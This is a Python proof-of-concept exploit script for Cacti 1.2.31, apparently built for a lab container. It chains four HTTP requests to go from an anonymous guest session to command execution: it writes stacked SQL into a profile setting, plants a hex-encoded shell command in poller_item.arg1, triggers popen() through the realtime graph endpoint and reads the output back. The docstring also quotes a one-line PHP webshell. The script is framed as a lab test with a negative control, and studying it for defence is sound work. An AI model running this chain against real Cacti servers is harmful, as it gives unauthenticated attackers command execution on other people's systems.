#!/usr/bin/env python3
"""Cacti 1.2.31 -- "4HTTP2ROOT" / "4HTTP2SHELL": unauthenticated guest to command
execution in four HTTP requests.

No CVE has been assigned and Cacti has not released 1.2.32, so there is no fixed
build to diff against. `--expect clean` is a *negative control*, not a patched
build: it turns the guest user off and shows the same four requests all fail. That
proves guest identity is a necessary condition; it does not prove a patch works,
because no patch exists. This is stated here and in the report rather than being
given a version number it does not have.

The chain, each step depending on the one before:

  1  GET  auth_profile.php                        anonymous guest session + CSRF token
  2  POST auth_profile.php?action=update_data     write stacked SQL into a numeric
                                                  setting; the store does not type-check
  3  GET  graph_view.php?action=preview&clear=1   clear=1 falls back to the stored
                                                  default, and the default path never
                                                  runs FILTER_VALIDATE_INT, so the value
                                                  reaches LIMIT and PDO runs the UPDATE
  4  GET  graph_realtime.php?action=init          the realtime poller hands
                                                  poller_item.arg1 to popen()

The verdict is end-to-end: step 2 writes `id > cache/...` into `poller_item.arg1`,
step 4 makes the poller run it, and the PoC then fetches that file back over HTTP and
requires `uid=` in the body. No status code is trusted anywhere, and nothing needs to
be executed inside the container to check the result.

Honest boundaries, from the report:

  * "root" is conditional. The original author's lab ran the web tier as root, so
    their screenshot shows uid=0. Here Apache runs as www-data, so the command runs
    as www-data. Escalating from www-data to root needs a different vulnerability and
    is not part of this chain. Calling this image "direct root" would be false.
  * No lateral movement, no persistence, no webshell. The PoC writes a static output
    file; the author's original wrote a live `<?php system($_GET['c']);?>` webshell.
    Command execution is already proven, and a webshell would only add risk.

Usage:
    ./4http2root.py --expect exploit --target http://127.0.0.1:32793/cacti
    ./4http2root.py --expect clean   --target http://127.0.0.1:32793/cacti

Exit 0 only when the observed behaviour matches --expect.
"""

from __future__ import annotations

import argparse
import html as _html
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

MARKER_REL = "cache/4http2root-proof.txt"   # www-data can write it, HTTP can serve it
WEBROOT = "/var/www/html/cacti"

EXPECT = {
    "exploit": "guest enabled -- the four requests reach popen()",
    "clean": "guest disabled -- the chain stops at step 1",
}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **kw):        # a redirect is a result, not a detour
        return None


class _NoProxy(urllib.request.ProxyHandler):
    """Never use a proxy. With a global http_proxy set, requests to a published
    container port get hijacked by it and hang -- and the host capture then holds
    none of the lab's traffic."""

    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(_NoProxy(), NoRedirect)


def http(url, *, method="GET", data=None, cookie=None, timeout=30):
    req = urllib.request.Request(url, method=method, data=data)
    if cookie:
        req.add_header("Cookie", cookie)
    req.add_header("User-Agent", "cacti-4http2root-lab/1.0")
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read(), r.headers
    except urllib.error.HTTPError as e:
        body = e.read()
        e.close()
        return e.code, body, e.headers
    except Exception as e:                                   # noqa: BLE001
        return 0, f"<request failed: {e}>".encode(), {}


def page_text(raw):
    t = raw.decode("utf-8", "replace")
    t = re.sub(r"<script.*?</script>", " ", t, flags=re.S | re.I)
    t = re.sub(r"<style.*?</style>", " ", t, flags=re.S | re.I)
    t = re.sub(r"<[^>]+>", " ", t)
    return re.sub(r"\s+", " ", _html.unescape(t)).strip()


class Run:
    def __init__(self, expect, base):
        self.expect = expect
        self.base = base
        self.rows = []

    def add(self, name, ok, observed, expected, **extra):
        if not isinstance(ok, bool):
            raise TypeError(f"{name}: ok must be a bool, got {type(ok).__name__}")
        self.rows.append({"request": name, "observed": observed,
                          "expected": expected, "ok": ok, **extra})
        print(f"  {name:<44}{observed:<24}{expected:<24}"
              f"{'OK' if ok else 'MISMATCH'}", flush=True)
        return ok

    def finish(self, headline_ok, headline, json_path=None):
        ok = headline_ok and all(r["ok"] for r in self.rows)
        print()
        print(f"identifier     : none -- no CVE assigned, Cacti has not released 1.2.32")
        print(f"target         : {self.base}")
        print(f"expected mode  : {self.expect}  ({EXPECT[self.expect]})")
        print(f"HEADLINE       : {'CONFIRMED' if ok else 'NOT CONFIRMED'} -- {headline}")
        if json_path:
            with open(json_path, "w", encoding="utf-8") as fh:
                json.dump({"expect": self.expect, "target": self.base,
                           "headline": headline, "confirmed": ok,
                           "rows": self.rows}, fh, indent=2)
            print(f"raw results    : {json_path}")
        return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--expect", choices=sorted(EXPECT), default="exploit",
                    help="exploit = guest enabled (vulnerable), clean = guest disabled "
                         "(negative control, NOT a patched build)")
    ap.add_argument("--target", required=True, help="http://host:port/cacti")
    ap.add_argument("--json", metavar="PATH", help="also write raw results as JSON")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    run = Run(args.expect, base)
    exploit_mode = args.expect == "exploit"

    print(f"  {'request':<44}{'observed':<24}{'expected':<24}verdict")
    print("  " + "-" * 100)

    # ---------------------------------------------------------------- step 1
    # Anonymous request for the guest session. In exploit mode this must return a
    # profile page with a CSRF token; in clean mode it must return the login page.
    st, body, hdrs = http(base + "/auth_profile.php?tab=general&header=false")
    raw = body.decode("utf-8", "replace")
    text = page_text(body)
    setc = hdrs.get("Set-Cookie", "") if hasattr(hdrs, "get") else ""
    cookie = setc.split(";")[0] if setc else None
    m = re.search(r"csrfMagicToken='([^']*)'", raw)
    token = m.group(1) if m else None
    is_login = "Login to Cacti" in text
    is_profile = "User Profile" in text or "full_name" in raw
    got_guest = bool(token) and is_profile and not is_login

    if exploit_mode:
        run.add("1  GET auth_profile.php (anonymous)", got_guest,
                "guest session" if got_guest else
                ("login page" if is_login else f"HTTP {st}"),
                "guest session", status=st, has_token=bool(token))
    else:
        # The control passes when the anonymous request is refused the profile.
        run.add("1  GET auth_profile.php (anonymous)", not got_guest,
                "login page" if is_login else
                ("guest session" if got_guest else f"HTTP {st}"),
                "login page", status=st)

    if not got_guest:
        if exploit_mode:
            print("\nERROR: the guest session was not issued. The container is probably "
                  "not in LAB_MODE=exploit, so the chain cannot start and this run "
                  "measured nothing.", file=sys.stderr)
            return run.finish(False, "the chain did not start: guest identity "
                                     "unavailable, so no step was exercised", args.json)
        # clean mode: stopping here is the expected result, and the row above
        # already recorded whether it did.
        return run.finish(True, clean_headline(False), args.json)

    # ---------------------------------------------------------------- step 2
    cmd = f"id > {WEBROOT}/{MARKER_REL}"
    payload = (f"1;UPDATE poller_item SET arg1=0x{cmd.encode().hex()} "
               f"WHERE local_data_id=1;-- ")
    post = urllib.parse.urlencode({
        "__csrf_magic": token,
        "name": "preview_graphs_per_page",
        "value": payload,
    }).encode()
    st2, body2, _ = http(base + "/auth_profile.php?tab=general&action=update_data"
                                 "&header=false",
                         method="POST", data=post, cookie=cookie)
    wrote = st2 == 200
    run.add("2  POST update_data (stacked SQL)", wrote,
            f"HTTP {st2}, {len(body2)}B", "HTTP 200", status=st2)

    # ---------------------------------------------------------------- step 3
    st3, body3, _ = http(base + "/graph_view.php?action=preview&page=1&clear=1",
                         cookie=cookie)
    text3 = page_text(body3)
    denied = "DO NOT HAVE RIGHTS" in text3.upper() or "Login to Cacti" in text3
    preview_ok = st3 == 200 and not denied
    run.add("3  GET graph_view preview&clear=1", preview_ok,
            f"HTTP {st3}" + (", denied" if denied else ", preview rendered"),
            "HTTP 200, not denied", status=st3)
    if not preview_ok:
        print(f"\nERROR: the stacked SQL never ran ({text3[:120]})", file=sys.stderr)
        return run.finish(False, "step 3 was refused", args.json)

    # ---------------------------------------------------------------- step 4
    st4, body4, _ = http(base + "/graph_realtime.php?action=init&local_graph_id=1"
                               "&ds_step=10&size=90", cookie=cookie)
    rt_ok, graph_id = False, None
    try:
        j = json.loads(body4.decode("utf-8", "replace"))
        rt_ok = "local_graph_id" in j
        graph_id = j.get("local_graph_id")
    except ValueError:
        pass
    run.add("4  GET graph_realtime init (popen)", rt_ok,
            f"HTTP {st4}, graph={graph_id}" if rt_ok else f"HTTP {st4}, no JSON",
            "JSON with local_graph_id", status=st4)

    # ---------------------------------------------------------------- verdict
    # The only row that proves execution: fetch the file the injected command wrote.
    st5, body5, _ = http(f"{base}/{MARKER_REL}")
    output = page_text(body5)
    executed = st5 == 200 and bool(re.search(r"uid=\d+", output))
    run.add("5  GET the injected command's output", executed,
            output[:40] if executed else f"HTTP {st5}, no uid=",
            "uid= in body", status=st5, body=output[:200])

    if exploit_mode:
        headline = (f"anonymous guest reached popen() in four requests and the command's "
                    f"output was read back over HTTP: {output.strip()[:70]}"
                    if executed else "the injected command did not run")
        return run.finish(executed, headline, args.json)
    # Reaching here in clean mode means the chain ran when the guest user was
    # supposed to be disabled -- the opposite of the control's expected result.
    return run.finish(False, clean_headline(executed), args.json)


def clean_headline(executed):
    """The clean-mode headline, kept separate from the exploit one so a mismatch
    does not print a sentence describing the opposite mode."""
    if executed:
        return ("the guest user is supposed to be disabled, yet the full four-request "
                "chain still ran -- this instance is NOT in the control state")
    return ("with the guest user disabled the chain stops at step 1: the anonymous "
            "request is answered with the login page, so no CSRF token and no "
            "settings write are reachable")


if __name__ == "__main__":
    sys.exit(main())
